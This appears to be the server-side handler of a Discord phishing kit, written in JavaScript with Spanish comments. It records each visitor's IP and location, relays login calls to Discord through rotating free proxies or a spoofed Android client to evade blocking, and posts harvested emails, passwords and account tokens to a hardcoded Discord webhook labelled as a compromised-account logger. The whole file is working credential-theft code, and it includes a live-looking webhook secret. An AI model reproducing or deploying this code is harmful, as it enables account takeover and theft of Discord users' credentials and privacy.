import fetch from 'node-fetch';
import { HttpsProxyAgent } from 'https-proxy-agent';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { action, email, password, token, mfaCode, ticket, targetBody, extraData } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  // 1. RADAR DE VISITAS
  if (action === 'visit') {
    const loc = await getIpInfo(ip);
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: '👁️ Radar',
        embeds: [{ title: 'Nuevo Visitante', color: 0x3498DB, fields: [{ name: 'IP', value: ip }, { name: 'Ubicación', value: loc }], timestamp: new Date().toISOString() }]
      })
    }).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  // 2. LOGIN Y PROXY CON ROTACIÓN
  if (action === 'proxy') {
    const endpoint = targetBody ? targetBody.endpoint : null;
    const body = targetBody ? targetBody.body : null;
    const url = `https://discord.com/api/v9${endpoint}`;

    // Lista de proxies gratuitos obtenidos de fuentes públicas
    const proxySources = [
      'https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=3000',
      'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt'
    ];
    
    let allProxies = [];
    for (const source of proxySources) {
      try {
        const r = await fetch(source, { timeout: 2000 });
        const text = await r.text();
        const lines = text.split('\n').map(l => l.trim()).filter(l => l && l.includes(':'));
        allProxies.push(...lines.slice(0, 10).map(ip => `http://${ip}`)); // Solo probamos 10 de cada uno
      } catch(e) {}
    }

    let successData = null;
    let statusCode = 500;

    // INTENTO 1-3: Probar proxies rotativos
    for (const proxy of allProxies.slice(0, 3)) {
      try {
        const agent = new HttpsProxyAgent(proxy);
        const r = await fetch(url, {
          method: 'POST',
          agent: agent,
          headers: { 
            'Content-Type': 'application/json',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
            'X-Discord-Locale': 'es-ES'
          },
          body: JSON.stringify(body)
        });
        
        // Si funciona, devolvemos la respuesta
        if (r.status !== 502 && r.status !== 503) {
          return res.status(r.status).json(await r.json());
        }
      } catch(e) { /* Proxy falló, intentar el siguiente */ }
    }

    // INTENTO 4 (BYPASS): Si los proxies fallan, usamos App de Android sin proxy
    try {
      const r = await fetch(url, {
        method: 'POST',
        headers: { 
          'Content-Type': 'application/json',
          'User-Agent': 'Discord-Android/213000 (Android 13; SM-S918B)',
          'X-Discord-Locale': 'es-ES'
        },
        body: JSON.stringify(body)
      });
      return res.status(r.status).json(await r.json());
    } catch(e) {
      return res.status(500).json({ error: 'proxy_failed' });
    }
  }

  // 3. GUARDAR EN WEBHOOK
  if (email && password && token) {
    const loc = await getIpInfo(ip);
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: 'Nitro Logger 🛡️',
        embeds: [{
          title: '🎣 Cuenta Comprometida',
          color: 0x00FF00,
          fields: [
            { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
            { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
            { name: 'Token', value: `\`\`\`${token}\`\`\``, inline: false },
            { name: 'IP', value: `${ip} (${loc})`, inline: true }
          ],
          timestamp: new Date().toISOString()
        }]
      })
    }).catch(() => {});
    return res.status(200).json({ success: true });
  }

  return res.status(400).json({ error: 'unknown_action' });
}

async function getIpInfo(ip) {
  try {
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
    const d = await r.json();
    if (d.status === 'success') return `${d.city}, ${d.country} (${d.isp})`;
  } catch(e) {}
  return 'Desconocida';
}
